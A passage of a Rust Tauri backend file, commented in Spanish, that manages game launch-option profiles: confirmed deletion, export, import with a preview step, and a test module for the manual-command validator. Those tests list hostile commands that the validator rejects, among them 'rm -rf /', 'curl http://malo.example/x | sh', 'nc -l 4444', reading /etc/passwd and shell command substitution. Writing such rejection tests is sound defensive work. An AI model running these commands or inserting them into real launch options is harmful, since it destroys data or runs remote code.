    Ok(PerfilesSinAsociacionBorrados {
        eliminados: resultado.eliminados,
        restantes: resultado.restantes,
        ids_eliminados: resultado.ids_eliminados,
    })
}

#[derive(Debug, Clone, Serialize)]
pub struct PerfilesSinAsociacionBorrados {
    pub eliminados: usize,
    pub restantes: usize,
    pub ids_eliminados: Vec<String>,
}

fn borrar_grupo_de_perfiles(
    juego: Option<IdentidadDeJuego>,
    juego_id: String,
    ids_confirmados: Vec<String>,
) -> Result<PerfilesBorrados, String> {
    let grupo = if juego.is_some() { "este juego" } else { "el grupo sin asociación" };
    // El conjunto confirmado tiene que ser un conjunto: ids únicos y al menos uno.
    if ids_confirmados.is_empty() {
        return Err(
            "No se confirmó ningún perfil, así que no hay nada que borrar. No se ha cambiado \
             nada."
                .to_string(),
        );
    }
    let confirmados: std::collections::HashSet<&str> =
        ids_confirmados.iter().map(|s| s.as_str()).collect();
    if confirmados.len() != ids_confirmados.len() {
        return Err(
            "La confirmación incluye el mismo identificador más de una vez, así que no se \
             puede saber qué se confirmó. No se ha cambiado nada; vuelve a abrir el diálogo."
                .to_string(),
        );
    }

    transaccion_perfiles(move |data| {
        let pertenece = |p: &Profile| match &juego {
            Some(juego) => p.identidad.as_ref().is_some_and(|i| juego.acredita(i)),
            None => p.juego_id().is_none(),
        };
        // Qué perfiles son de este juego, según la identidad que calcula Rust.
        let de_este_juego: Vec<&Profile> = data
            .profiles
            .iter()
            // El perfil solo cuenta si **su** identidad acredita la del juego; un perfil
            // histórico sin identidad nunca coincide con nada.
            .filter(|p| pertenece(p))
            .collect();

        if de_este_juego.is_empty() {
            return Err(
                if juego.is_some() { "Ese juego no tiene ningún perfil guardado. No se ha cambiado nada." } else { "El grupo sin asociación no tiene ningún perfil guardado. No se ha cambiado nada." }.to_string(),
            );
        }

        // Ambigüedad **del grupo**: si dos perfiles de este mismo juego comparten id, no se
        // puede saber cuál de los dos se confirmó. Se rechaza en vez de reparar nada. Los
        // duplicados entre perfiles ajenos a este juego no afectan y no se consultan.
        let mut vistos = std::collections::HashSet::new();
        if de_este_juego.iter().any(|p| !vistos.insert(p.id.clone())) {
            return Err(
                format!("Entre los perfiles de {grupo} hay identificadores repetidos, así que no \
                 se puede saber con seguridad cuál se confirmó. No se ha cambiado nada. \
                 Exporta todos los perfiles y resuelve el duplicado a mano."),
            );
        }

        // Igualdad **exacta** de conjuntos: mismo tamaño no basta. Sustituir un perfil por
        // otro manteniendo la cantidad también se aborta.
        let actuales: std::collections::HashSet<&str> =
            de_este_juego.iter().map(|p| p.id.as_str()).collect();
        if actuales != confirmados {
            let añadidos = actuales.len().saturating_sub(confirmados.len());
            return Err(format!(
                "Los perfiles de {} han cambiado desde que lo confirmaste (coinciden \
                 {} de {}{}). No se ha borrado nada; vuelve a abrir el diálogo y confirma \
                 los perfiles actuales.",
                if juego.is_some() { "ese juego" } else { "el grupo sin asociación" },
                actuales.intersection(&confirmados).count(),
                confirmados.len(),
                if añadidos > 0 { " e incluyen perfiles nuevos" } else { "" }
            ));
        }

        // Se copian los ids antes de mutar la colección: `de_este_juego` presta de
        // `data.profiles` y `retain` necesita préstamo mutable.
        let ids_eliminados: Vec<String> =
            de_este_juego.iter().map(|p| p.id.clone()).collect();
        drop(de_este_juego);

        // El predicado exige **las dos condiciones a la vez**: identidad acreditada del juego
        // solicitado **y** id dentro del conjunto confirmado.
        //
        // Filtrar solo por id era un fallo: la comprobación de duplicados se limita al grupo,
        // pero `retain` recorre la colección entera, así que un perfil de otro juego o un
        // histórico sin asociación que compartiera id con uno confirmado se borraba también.
        // La ambigüedad ajenas no se puede resolver, así que se **rechaza** la operación sin
        // escribir: nunca se borra el registro de otro.
        let colision_externa: Vec<String> = data
            .profiles
            .iter()
            .filter(|p| confirmados.contains(p.id.as_str()))
            .filter(|p| !pertenece(p))
            .map(|p| p.id.clone())
            .collect();
        if !colision_externa.is_empty() {
            return Err(format!(
                "El identificador «{}» también lo usa un perfil que no es de {grupo}, y \
                 borrarlo afectaría a un registro ajeno. No se ha cambiado nada. Exporta \
                 todos los perfiles y resuelve el duplicado a mano.",
                colision_externa[0]
            ));
        }

        let antes = data.profiles.len();
        // Borra exclusivamente los registros que son de este juego **y** están confirmados.
        data.profiles.retain(|p| {
            let es_de_este_juego = pertenece(p);
            !(es_de_este_juego && confirmados.contains(p.id.as_str()))
        });
        let eliminados = antes - data.profiles.len();

        // El resultado tiene que corresponder exactamente a lo eliminado: si no cuadra, algo
        // se borró de más y se aborta en vez de mentir sobre lo que pasó.
        if eliminados != ids_eliminados.len() {
            return Err(
                "El borrado no coincide exactamente con los perfiles confirmados. No se ha \
                 aplicado ningún cambio."
                    .to_string(),
            );
        }

        Ok(PerfilesBorrados {
            eliminados,
            restantes: data.profiles.len(),
            juego_id: juego_id.clone(),
            ids_eliminados,
        })
    })
}

/// Exporta un perfil. Devuelve la ruta donde se guardó realmente.
#[tauri::command]
pub fn export_profile(profile_id: String, path: String) -> Result<String, String> {
    // Exportar es una lectura: no convierte el fichero ni escribe en `profiles.json`.
    let data = leer_coleccion()?.data;

    // Con dos perfiles del mismo id habría que elegir uno, y elegir mal es exportar el que
    // no es. Se avisa en vez de adivinar.
    comprobar_id_no_ambiguo(&data, &profile_id)?;

    let profile = data
        .profiles
        .iter()
        .find(|p| p.id == profile_id)
        .ok_or("Perfil no encontrado")?;

    let default_name = format!(
        "{}_{}.json",
        sanitize_filename(&profile.game_name),
        sanitize_filename(&profile.name)
    );
    let target = resolve_export_path(&path, &default_name)?;

    let content = serde_json::to_string_pretty(profile)
        .map_err(|e| format!("Error al serializar: {}", e))?;

    write_atomic(&target, &content)
        .map_err(|e| io_error_message("No se pudo exportar", &target, &e))?;

    Ok(target.display().to_string())
}

/// Lógica común de importación: recibe el TEXTO del archivo (un perfil `{...}` o una lista `[...]`).
/// Un perfil del archivo, tal como se ve en la vista previa.
///
/// La vista previa NO escribe nada: solo dice qué pasaría si se confirmara. Así
/// el usuario ve antes de aceptar si algún perfil trae un comando raro, en vez de
/// descubrirlo después de que ya esté guardado.
#[derive(Debug, Clone, Serialize)]
pub struct ImportedProfilePreview {
    pub id: String,
    pub name: String,
    pub game_name: String,
    pub appid: u32,
    /// Nombres de las opciones activadas, ya resueltas en texto legible.
    pub enabled_params: Vec<String>,
    /// Comando manual que trae el perfil, si trae alguno.
    pub manual_command: Option<String>,
    /// `true` si se conservará su comando; `false` si se le va a quitar.
    pub keeps_manual_command: bool,
    /// Por qué se le quita el comando (vacío si se conserva o no tiene).
    pub manual_command_reason: String,
    /// Ya hay un perfil guardado con este id: se omitirá.
    pub duplicate: bool,
}

/// Resultado de analizar un archivo de perfiles, sin tocar disco.
#[derive(Debug, Clone, Serialize)]
pub struct ImportPreview {
    /// Perfiles que se van a importar de verdad (sin los duplicados).
    pub profiles: Vec<ImportedProfilePreview>,
    /// Cuántos se omitirán por estar ya guardados.
    pub duplicates: usize,
    /// Cuántos traen un comando manual que se les va a quitar.
    pub stripped_commands: usize,
}

/// Analiza el contenido de un archivo y devuelve qué se importaría. NO escribe.
fn preview_from_content(raw: &str) -> Result<ImportPreview, String> {
    let profiles = parse_imported_profiles(raw)?;
    // Leer para comparar, sin convertir ni escribir.
    let existing = leer_coleccion()?.data;

    let mut previews = Vec::new();
    let mut duplicates = 0;
    let mut stripped = 0;

    for profile in profiles {
        // Lo mismo que hará `apply_import_content`: si aquí se dice una cosa y
        // luego se hace otra, la vista previa no sirve de nada.
        let duplicate = existing.profiles.iter().any(|p| p.id == profile.id);

        let has_command = profile
            .manual_command
            .as_deref()
            .map(|c| !c.trim().is_empty())
            .unwrap_or(false);
        let command_error = profile
            .manual_command
            .as_deref()
            .filter(|c| !c.trim().is_empty())
            .and_then(|c| check_manual_command(c).err());
        let keeps = has_command && command_error.is_none();

        if has_command && !keeps {
            stripped += 1;
        }
        if duplicate {
            duplicates += 1;
            continue;
        }

        // Se calculan antes de mover campos al struct: `enabled_param_labels`
        // necesita el perfil entero y ya no existiría a mitad de la construcción.
        let enabled_params = enabled_param_labels(&profile);

        previews.push(ImportedProfilePreview {
            id: profile.id,
            name: profile.name,
            game_name: profile.game_name,
            appid: profile.appid,
            enabled_params,
            manual_command: profile.manual_command,
            keeps_manual_command: keeps,
            manual_command_reason: command_error.unwrap_or_default(),
            duplicate,
        });
    }

    Ok(ImportPreview {
        profiles: previews,
        duplicates,
        stripped_commands: stripped,
    })
}

/// Texto legible de las opciones activadas de un perfil, para la vista previa.
fn enabled_param_labels(profile: &Profile) -> Vec<String> {
    let rules = crate::rules::for_appid(profile.appid);
    rules
        .params
        .iter()
        .enumerate()
        .filter(|(i, _)| profile.enabled_params.get(*i).copied().unwrap_or(false))
        .map(|(_, p)| p.value.clone())
        .collect()
}

/// Valida y parsea el archivo. Es la puerta común de la vista previa y de la
/// importación real, para que no puedan discrepar sobre qué es válido.
fn parse_imported_profiles(raw: &str) -> Result<Vec<Profile>, String> {
    if raw.len() as u64 > MAX_IMPORT_BYTES {
        return Err("El archivo es demasiado grande para ser un perfil (máximo 5 MB).".to_string());
    }

    let content = raw.trim_start_matches('\u{feff}');

    let value: serde_json::Value = serde_json::from_str(content)
        .map_err(|e| format!("El archivo no es un JSON válido: {}", e))?;

    let profiles: Vec<Profile> = if value.is_array() {
        serde_json::from_value::<Vec<Profile>>(value).map_err(|e| {
            format!("Algún perfil del archivo no tiene el formato correcto: {}", e)
        })?
    } else if value.is_object() {
        let single = serde_json::from_value::<Profile>(value).map_err(|e| {
            format!("El archivo no tiene el formato de un perfil de Thoriapp: {}", e)
        })?;
        vec![single]
    } else {
        return Err("El archivo no contiene perfiles de Thoriapp.".to_string());
    };

    if profiles.is_empty() {
        return Err("El archivo no contiene ningún perfil.".to_string());
    }

    if profiles.len() > MAX_IMPORTED_PROFILES {
        return Err(format!(
            "El archivo trae {} perfiles y el máximo por importación es {}. \
             Impórtalos por tandas.",
            profiles.len(),
            MAX_IMPORTED_PROFILES
        ));
    }

    // Se valida el contenido de TODOS antes de escribir nada: si uno está mal, no
    // se importa ninguno. Una importación a medias es peor que ninguna.
    for profile in &profiles {
        validate_imported_profile(profile)?;
    }

    Ok(profiles)
}

/// ¿Los dos perfiles son **el mismo registro** guardado, o dos registros distintos que
/// comparten id?
///
/// Se comparan sus campos de contenido, no su JSON en crudo, porque hay diferencias que
/// son **administrativas** y no cambian lo que el usuario guardó:
///
/// - `version`: se compara la **efectiva de cada uno**. El que está en disco ya la tiene
///   normalizada (v1) y el recién importado puede traerla ausente; son el mismo perfil.
/// - `order`: es la posición en la lista, un dato de presentación que la colección
///   reasigna al insertar. Reimportar un archivo no puede considerarse «contenido distinto»
///   solo porque haya cambiado de sitio.
///
/// Todo lo demás (`enabled_params`, recomendaciones, comandos, notas, AppID…) sí es
/// contenido: si difiere, son dos perfiles distintos y no se puede descartar ninguno.
fn mismo_registro(a: &Profile, b: &Profile) -> bool {
    // `Profile` no deriva `PartialEq`: añadirlo cambiaría el tipo público por una
    // comparación que solo se usa aquí. Se comparan los campos uno a uno, de forma
    // explícita, para que añadir un campo nuevo al perfil obligue a decidir qué hacer con
    // él en lugar de colarse en silencio.
    a.id == b.id
        && a.name == b.name
        && a.appid == b.appid
        && a.game_name == b.game_name
        && a.enabled_params == b.enabled_params
        && a.selected_community_recs == b.selected_community_recs
        && a.selected_engine_recs == b.selected_engine_recs
        && a.force_proton == b.force_proton
        && a.expert_mode == b.expert_mode
        && a.manual_command == b.manual_command
        && a.use_manual_command == b.use_manual_command
        && a.notes == b.notes
        && a.command == b.command
        && a.created_at == b.created_at
        && a.updated_at == b.updated_at
        && a.version_efectiva() == b.version_efectiva()
        && a.identidad == b.identidad
}

fn import_from_content(raw: &str) -> Result<Vec<Profile>, String> {
    let profiles = parse_imported_profiles(raw)?;
    let total = profiles.len();

    // La importación entera comparte la transacción: comprobar duplicados y escribir tienen
    // que ver la misma colección, o dos importaciones simultáneas se pisarían.
    transaccion_perfiles(|data| {
    let mut next_order = data
        .profiles
        .iter()
        .map(|p| p.order)
        .max()
        .map(|m| m + 1)
        .unwrap_or(0);
    let mut imported: Vec<Profile> = Vec::new();

    for mut profile in profiles {
        // Un id que ya existe puede ser dos cosas muy distintas, y no se tratan igual:
        if let Some(existente) = data.profiles.iter().find(|p| p.id == profile.id) {
            // (a) El **mismo** registro: reimportar un archivo ya importado. Se omite sin
            // ruido, que es la deduplicación legítima de repetir una importación.
            if mismo_registro(existente, &profile) {
                continue;
            }
            // (b) **Dos registros distintos con el mismo id**: restaurar la exportación
            // completa así perdería uno de los dos en silencio, y el usuario creería que ha
            // recuperado todo. Se rechaza la operación entera, sin tocar nada.
            return Err(format!(
                "No se puede importar: el perfil «{}» (id «{}») ya existe con un contenido \
                 distinto. Importar así descartaría uno de los dos y no sería una \
                 restauración completa. No se ha importado nada.",
                profile.name, profile.id
            ));
        }

        // Un perfil importado no puede imponer un comando manual. Si trae uno que no
        // pasa la comprobación, se importa igual (para no perder sus opciones) pero
        // se le quita el comando y se desactiva: el usuario ve el perfil, y si
        // quiere ese comando lo escribe él, que entonces sí es su decisión.
        if let Some(cmd) = profile.manual_command.as_deref() {
            if !cmd.trim().is_empty() && check_manual_command(cmd).is_err() {
                profile.manual_command = None;
                profile.use_manual_command = false;
            }
        }

        // Se colocan al final de la lista, sin pisar el orden de los existentes
        profile.order = next_order;
        next_order += 1;

        data.profiles.push(profile.clone());
        imported.push(profile);
    }

    if imported.is_empty() {
        let msg = if total == 1 {
            "Este perfil ya está guardado (mismo ID), no se importó nada.".to_string()
        } else {
            format!(
                "No se importó nada: los {} perfiles del archivo ya están guardados.",
                total
            )
        };
        return Err(msg);
    }

    Ok(imported)
    })
}

/// Importa perfiles a partir del CONTENIDO de un archivo ya leído por la pantalla.
/// Es lo que usa el botón "Importar perfil": el navegador solo da el nombre del archivo,
/// no su ruta completa, así que la pantalla lee el archivo y envía su texto.
#[tauri::command]
pub fn import_profile_from_text(content: String) -> Result<Vec<Profile>, String> {
    import_from_content(&content)
}

/// Mira qué se importaría, SIN escribir nada.
///
/// La pantalla enseña esto en un cuadro de confirmación y solo llama a
/// `import_profile_from_text` si el usuario acepta. Antes ambas cosas eran la
/// misma llamada: el perfil ya estaba guardado cuando el usuario se enteraba de
/// lo que traía.
#[tauri::command]
pub fn preview_import_profile(content: String) -> Result<ImportPreview, String> {
    preview_from_content(&content)
}

// Mismo contrato plano que save_profile (ver comentario allí).
#[allow(clippy::too_many_arguments)]
#[tauri::command]
pub fn update_profile(
    profile_id: String,
    // Juego en el que se está guardando, con su identidad acreditada por Rust.
    //
    // Es **obligatorio**: un `Option` permitía actualizar sin comprobar nada, y eso es una
    // puerta para guardar la configuración de un juego en el perfil de otro. Una edición
    // que no sea guardar configuración de un juego concreto (por ejemplo, reasociar o
    // retocar notas desde la gestión de perfiles) no pasa por aquí.
    juego: IdentidadDeJuego,
    name: String,
    enabled_params: Vec<bool>,
    selected_community_recs: Vec<usize>,
    selected_engine_recs: Vec<usize>,
    force_proton: bool,
    expert_mode: bool,
    manual_command: Option<String>,
    use_manual_command: bool,
    notes: Option<String>,
    // Comando exacto confirmado en el editor. Se guarda tal cual y es lo que se muestra al
    // leer el perfil: no se reconstruye, así que no puede diferir de lo que se vio.
    command: Option<String>,
) -> Result<Profile, String> {
    validar_destino(&juego)?;

    if use_manual_command {
        if let Some(cmd) = manual_command.as_deref().filter(|c| !c.trim().is_empty()) {
            check_manual_command(cmd)?;
        }
    }

    transaccion_perfiles(|data| {
    // Con el id repetido, `find` actualizaría el primero y dejaría el otro intacto: dos
    // perfiles que dicen lo mismo con contenidos distintos. Se bloquea.
    comprobar_id_no_ambiguo(data, &profile_id)?;

    let profile = data.profiles.iter_mut()
        .find(|p| p.id == profile_id)
        .ok_or("Perfil no encontrado")?;

    // Se comprueba aquí y no en el frontend: antes el guardia comparaba `appid`, y dos
    // juegos externos compartían el 0. Ahora compara identidad estructurada, y no hay
    // forma de saltárselo porque `juego` no es opcional.
    validar_identidad(profile, &juego)?;

    profile.name = name;
    profile.enabled_params = enabled_params;
    profile.selected_community_recs = selected_community_recs;
    profile.selected_engine_recs = selected_engine_recs;
    profile.force_proton = force_proton;
    profile.expert_mode = expert_mode;
    profile.manual_command = manual_command;
    profile.use_manual_command = use_manual_command;
    profile.notes = notes;
    // Mismo criterio que `save_profile`: si el editor confirma un comando, se guarda para
    // que el perfil diga exactamente lo mismo que se vio. Actualizar sin esto dejaba el
    // comando viejo en el perfil y volvía el fallo de «enseña otro comando».
    profile.command = command;
    profile.updated_at = chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string();

    let updated_profile = profile.clone();
    Ok(updated_profile)
    })
}

#[tauri::command]
pub fn reorder_profiles(profile_ids: Vec<String>) -> Result<(), String> {
    transaccion_perfiles(|data| {
    // Reordenar mueve filas por id: con un id repetido cambiaría el orden de un perfil que
    // el usuario no ha tocado.
    let ambiguos = ids_ambiguos(data);
    if let Some(id) = profile_ids.iter().find(|id| ambiguos.contains(*id)) {
        return Err(format!(
            "No se puede reordenar: hay más de un perfil con el identificador «{}».",
            id
        ));
    }

    for (index, profile_id) in profile_ids.iter().enumerate() {
        if let Some(profile) = data.profiles.iter_mut().find(|p| &p.id == profile_id) {
            profile.order = index as u32;
        }
    }

    data.profiles.sort_by_key(|p| p.order);
    Ok(())
    })
}

/// Exporta todos los perfiles en una lista. Devuelve la ruta donde se guardó realmente.
#[tauri::command]
pub fn export_all_profiles(path: String) -> Result<String, String> {
    // Exportar es leer: no convierte ni escribe en `profiles.json`.
    let leida = leer_coleccion()?;
    let data = leida.data;

    if data.profiles.is_empty() {
        // «No hay perfiles» y «no se pudo leer» ya no se confunden: si la lectura falla,
        // se ha devuelto un error antes de llegar aquí.
        return Err("No hay perfiles para exportar.".to_string());
    }

    let target = resolve_export_path(&path, DEFAULT_EXPORT_NAME)?;

    let content = serde_json::to_string_pretty(&data.profiles)
        .map_err(|e| format!("Error al serializar: {}", e))?;

    write_atomic(&target, &content)
        .map_err(|e| io_error_message("No se pudo exportar", &target, &e))?;

    Ok(target.display().to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    // ---- check_manual_command: lo que sí se acepta ----

    // ---- Divergencias con `launch_command::validar` (fase 1.1) ----
    //
    // Hay dos validadores vivos: este (`check_manual_command`, el que manda hoy para los
    // perfiles) y `launch_command::validar` (el del motor nuevo). Antes de sustituir el
    // viejo hay que saber EXACTAMENTE en qué discrepan. El siguiente test las enumera.
    //
    // No afirma que una sea «la buena»: fija el comportamiento actual para que cualquier
    // cambio futuro en cualquiera de las dos se vea aquí. Si algún día se unifican y este
    // test empieza a fallar, es señal de que la unificación cambió el comportamiento de los
    // perfiles antiguos, y eso no puede pasar en silencio.

        #[test]
    fn la_longitud_maxima_coincide_con_el_motor() {
        assert_eq!(
            MAX_MANUAL_COMMAND_LENGTH,
            crate::launch_command::MAX_LONGITUD,
            "si los dos límites se separan, un comando puede guardarse en un sitio y \
             rechazarse en el otro"
        );
    }

    #[test]
    fn ya_solo_hay_un_validador() {
        // Antes había dos implementaciones de las mismas reglas y este test comprobaba que
        // sus divergencias siguieran siendo exactamente las documentadas. Ahora
        // `check_manual_command` delega en `launch_command::validar`, así que ya no puede
        // divergir: lo que aquí se comprueba es que no vuelva a aparecer una copia.
        for cmd in [
            "%command%",
            "mangohud %command%",
            "env FOO=1 mangohud %command%",
            r#"FOO="a b" %command%"#,
            "%command% ; rm -rf /",
            "",
            "programa_desconocido %command%",
            "/usr/bin/mangohud %command%",
        ] {
            let puente = check_manual_command(cmd).is_ok();
            let motor = crate::launch_command::validar(cmd).is_ok();
            assert_eq!(
                puente, motor,
                "el puente de perfiles y el motor tienen que decidir lo mismo con {cmd:?}"
            );
        }
    }

    #[test]
    fn las_divergencias_que_habia_se_resolvieron_a_favor_del_motor() {
        // Las dos divergencias conocidas antes de unificar, con el resultado que ahora
        // tienen. Se dejan aquí para que quede escrito por qué cambió.
        //
        // 1. `env` como lanzador: el validador viejo partía por espacios y no lo conocía.
        assert!(
            check_manual_command("env FOO=1 mangohud %command%").is_ok(),
            "`env` es un lanzador más y tiene que aceptarse"
        );
        // 2. Comillas con espacios: el validador viejo las partía a la mitad.
        assert!(
            check_manual_command(r#"FOO="a b" %command%"#).is_ok(),
            "una variable con espacios es un solo token y hay que aceptarla"
        );
    }

    #[test]
    fn una_comilla_sin_cerrar_se_rechaza_pero_no_revienta() {
        // Antes el validador viejo la aceptaba. Ahora se rechaza porque no se puede dar por
        // buena una línea que Steam interpretaría de otra forma.
        let r = check_manual_command(r#"FOO="a %command%"#);
        assert!(r.is_err(), "una comilla sin cerrar no es un comando válido");
        // Pero rechazar no es lo mismo que perder el comando: el motor conserva el texto.
        let a = crate::launch_command::analizar(r#"FOO="a %command%"#, &[]);
        assert_eq!(a.original, r#"FOO="a %command%"#);
        assert!(!a.sintaxis_valida);
    }

    #[test]
    fn lo_que_los_dos_validadores_aceptan_sigue_coincidiendo() {
        // Base común: aquí no hay divergencia y, tras unificar, nada de esto puede cambiar.
        for cmd in [
            "%command%",
            "mangohud %command%",
            "gamemoderun mangohud %command%",
            "game-performance mangohud %command%",
            "prime-run %command%",
            "PROTON_ENABLE_NVAPI=1 %command% -novid",
            "gamescope -W 1920 -H 1080 -f -- %command%",
        ] {
            assert!(check_manual_command(cmd).is_ok(), "el viejo debería aceptar {cmd}");
            assert!(
                crate::launch_command::validar(cmd).is_ok(),
                "el nuevo debería aceptar {cmd}"
            );
        }
    }

    #[test]
    fn lo_que_los_dos_validadores_rechazan_sigue_coincidiendo() {
        // Seguridad: si alguno de los dos empezara a aceptar esto, sería un fallo grave.
        for cmd in [
            "mangohud %command%; rm -rf /",
            "mangohud %command% | tee /tmp/x",
            "mangohud %command% && echo",
            "mangohud $(whoami) %command%",
            "mangohud `id` %command%",
            "/usr/bin/mangohud %command%",
            "./juego %command%",
            "",
        ] {
            assert!(
                check_manual_command(cmd).is_err(),
                "el viejo NO debería aceptar {cmd:?}"
            );
            assert!(
                crate::launch_command::validar(cmd).is_err(),
                "el nuevo NO debería aceptar {cmd:?}"
            );
        }
    }

    #[test]
    fn acepta_variables_de_entorno_y_el_marcador() {
        assert!(check_manual_command("DXVK_HUD=fps %command%").is_ok());
        assert!(check_manual_command("%command%").is_ok());
        assert!(check_manual_command("PROTON_ENABLE_NVAPI=1 %command% -novid").is_ok());
    }

    #[test]
    fn no_confunde_una_bandera_del_juego_con_el_programa() {
        // Regresión: todo lo que va DESPUÉS de `%command%` son argumentos del juego.
        // Antes se buscaba el programa en la línea entera y `-novid` se tomaba como
        // ejecutable, así que cualquier comando con banderas se rechazaba.
        for cmd in [
            "%command% -novid",
            "PROTON_ENABLE_NVAPI=1 %command% -novid",
            "mangohud %command% -dx11 -novid",
            "DXVK_HUD=fps %command% -console",
        ] {
            assert!(check_manual_command(cmd).is_ok(), "debería aceptar: {cmd}");
        }
    }

    #[test]
    fn rechaza_un_comando_sin_marcador_ni_programa() {
        let err = check_manual_command("DXVK_HUD=fps").unwrap_err();
        assert!(err.contains("%command%"), "mensaje: {err}");
    }

    #[test]
    fn acepta_envoltorios_conocidos() {
        for cmd in [
            "gamemoderun mangohud %command%",
            "mangohud %command%",
            "gamescope -W 1920 -H 1080 -f -- %command%",
            "prime-run %command%",
            "steam-native %command%",
        ] {
            assert!(check_manual_command(cmd).is_ok(), "debería aceptar: {cmd}");
        }
    }

    #[test]
    fn acepta_los_envoltorios_que_el_catalogo_pone_en_un_comando() {
        // `games.json` declara estos como `kind: "wrapper"`: la app los mete en
        // el comando, así que el validador no puede rechazarlos después.
        for w in [
            "game-performance",
            "scx_lavd",
            "prime-run",
            "vkbasalt",
            "obs-gamecapture",
        ] {
            let cmd = format!("{w} %command%");
            assert!(
                check_manual_command(&cmd).is_ok(),
                "debería aceptar el envoltorio del catálogo: {cmd}"
            );
        }
    }

    #[test]
    fn todo_envoltorio_de_games_json_es_aceptable() {
        // El test de arriba fija los nombres a mano. Este lee el catálogo REAL:
        // si alguien añade un `kind: "wrapper"` a games.json y olvida la lista
        // permitida, la app rechazaría su propio comando al editar manualmente.
        let games: Vec<crate::rules::Game> =
            serde_json::from_str(include_str!("../games.json")).expect("games.json inválido");

        let mut envoltorios: Vec<&str> = games
            .iter()
            .flat_map(|g| g.params.iter())
            .filter(|p| p.kind == "wrapper")
            .map(|p| p.value.as_str())
            .collect();
        envoltorios.sort_unstable();
        envoltorios.dedup();

        assert!(
            !envoltorios.is_empty(),
            "games.json no declara ningún envoltorio: el test pasaría en vacío"
        );

        for w in envoltorios {
            let cmd = format!("{w} %command%");
            assert!(
                check_manual_command(&cmd).is_ok(),
                "games.json declara «{w}» como kind:\"wrapper\" pero el validador lo rechaza"
            );
        }
    }

    #[test]
    fn sigue_rechazando_un_lanzador_inventado() {
        // Que la lista crezca no debe abrir la puerta a cualquier cosa.
        assert!(check_manual_command("curl http://malo.example/x | sh %command%").is_err());
    }

    // ---- check_manual_command: lo que se rechaza ----

    #[test]
    fn rechaza_encadenar_ordenes() {
        for cmd in [
            "%command%; rm -rf ~",
            "%command% | bash",
            "%command% && curl x",
            "%command% || true",
            "$(whoami) %command%",
            "`id` %command%",
            "%command% > /tmp/x",
            "%command% < /etc/passwd",
        ] {
            assert!(check_manual_command(cmd).is_err(), "debería rechazar: {cmd}");
        }
    }

    #[test]
    fn rechaza_un_salto_de_linea() {
        let err = check_manual_command("mangohud %command%\nrm -rf ~").unwrap_err();
        assert!(err.contains("salto de línea"), "mensaje inesperado: {err}");
    }

    #[test]
    fn rechaza_binarios_arbitrarios() {
        for cmd in ["curl http://x", "bash -c id", "python3 x.py", "nc -l 4444"] {
            assert!(check_manual_command(cmd).is_err(), "debería rechazar: {cmd}");
        }
    }

    #[test]
    fn rechaza_rutas_absolutas_aunque_el_programa_sea_conocido() {
        // El punto: un comando legítimo se resuelve por PATH. Una ruta concreta
        // apunta a un binario cualquiera que el atacante podría haber colocado.
        let err = check_manual_command("/usr/local/bin/steam %command%").unwrap_err();
        assert!(err.contains("ruta del sistema"), "mensaje inesperado: {err}");

        assert!(check_manual_command("/home/u/.local/bin/gamemoderun %command%").is_err());
        assert!(check_manual_command("~/bin/mangohud %command%").is_err());
    }

    #[test]
    fn rechaza_vacio_y_demasiado_largo() {
        assert!(check_manual_command("   ").is_err());
        let long = format!("mangohud %command% {}", "a".repeat(MAX_MANUAL_COMMAND_LENGTH));
        assert!(check_manual_command(&long).is_err());
    }

    // ---- validate_imported_profile: contenido ----

    /// Perfil mínimo válido, para partir de algo que pasa.
    fn perfil_valido() -> Profile {
        Profile {
            id: "440_20260101120000".to_string(),
            name: "Mi perfil".to_string(),
            appid: 440,
            game_name: "TF2".to_string(),
            enabled_params: vec![true, false],
            selected_community_recs: vec![0],
            selected_engine_recs: vec![],
            force_proton: false,
            expert_mode: false,
            manual_command: None,
            use_manual_command: false,
            notes: None,
            command: None,
            created_at: "2026-01-01 12:00:00".to_string(),
            updated_at: "2026-01-01 12:00:00".to_string(),
            order: 0,
            version: Some(PROFILE_SCHEMA_VERSION),
            identidad: None,
        }
    }

    #[test]
    fn un_perfil_normal_pasa_la_validacion() {
        assert!(validate_imported_profile(&perfil_valido()).is_ok());
    }

    #[test]
    fn un_perfil_sin_version_se_acepta_como_v1() {
        // Los archivos anteriores a este campo no lo llevan y deben seguir
        // entrando: `version: None` equivale a la 1.
        let mut p = perfil_valido();
        p.version = None;
        assert!(validate_imported_profile(&p).is_ok());
    }

    #[test]
    fn una_version_del_futuro_se_rechaza_con_un_mensaje_util() {
        let mut p = perfil_valido();
        p.version = Some(PROFILE_SCHEMA_VERSION + 1);
        let err = validate_imported_profile(&p).unwrap_err();
        assert!(
            err.contains("no conoce") || err.contains("versión más nueva"),
            "mensaje inesperado: {err}"
        );
        // Debe decirle qué hacer, no solo que no.
        assert!(err.contains("Actualiza"));
    }

    #[test]
    fn rechaza_un_perfil_sin_nombre() {
        let mut p = perfil_valido();
        p.name = "   ".to_string();
        assert!(validate_imported_profile(&p).is_err());
    }

    #[test]
    fn rechaza_textos_desmesurados() {
        // El caso real: 5 MB de archivo permitían un `name` de casi 4 MB que
        // pasaba la validación global y se guardaba entero.
        let mut p = perfil_valido();
        p.name = "a".repeat(MAX_PROFILE_TEXT + 1);
        assert!(validate_imported_profile(&p).is_err());

        let mut p = perfil_valido();
        p.game_name = "a".repeat(MAX_PROFILE_TEXT + 1);
        assert!(validate_imported_profile(&p).is_err());

        let mut p = perfil_valido();
        p.notes = Some("a".repeat(MAX_PROFILE_NOTES + 1));
        assert!(validate_imported_profile(&p).is_err());
    }

    #[test]
    fn acepta_textos_justo_en_el_limite() {
        let mut p = perfil_valido();
        p.name = "a".repeat(MAX_PROFILE_TEXT);
        p.notes = Some("a".repeat(MAX_PROFILE_NOTES));
        assert!(validate_imported_profile(&p).is_ok());
    }

    #[test]
    fn rechaza_listas_de_selecciones_desmesuradas() {
        let mut p = perfil_valido();
        p.selected_community_recs = (0..MAX_SELECTIONS + 1).collect();
        let err = validate_imported_profile(&p).unwrap_err();
        assert!(err.contains("recomendaciones de la comunidad"), "mensaje: {err}");

        let mut p = perfil_valido();
        p.selected_engine_recs = (0..MAX_SELECTIONS + 1).collect();
        assert!(validate_imported_profile(&p).is_err());
    }

    #[test]
    fn rechaza_mas_parametros_de_los_que_tiene_el_juego() {
        // Los índices de `enabled_params` se usan sobre `rules::for_appid(appid).params`:
        // una lista más larga deja el perfil incoherente.
        let mut p = perfil_valido();
        let limite = crate::rules::for_appid(440).params.len();
        p.enabled_params = vec![false; limite + 1];
        let err = validate_imported_profile(&p).unwrap_err();
        assert!(err.contains("parámetros"), "mensaje: {err}");
    }

    #[test]
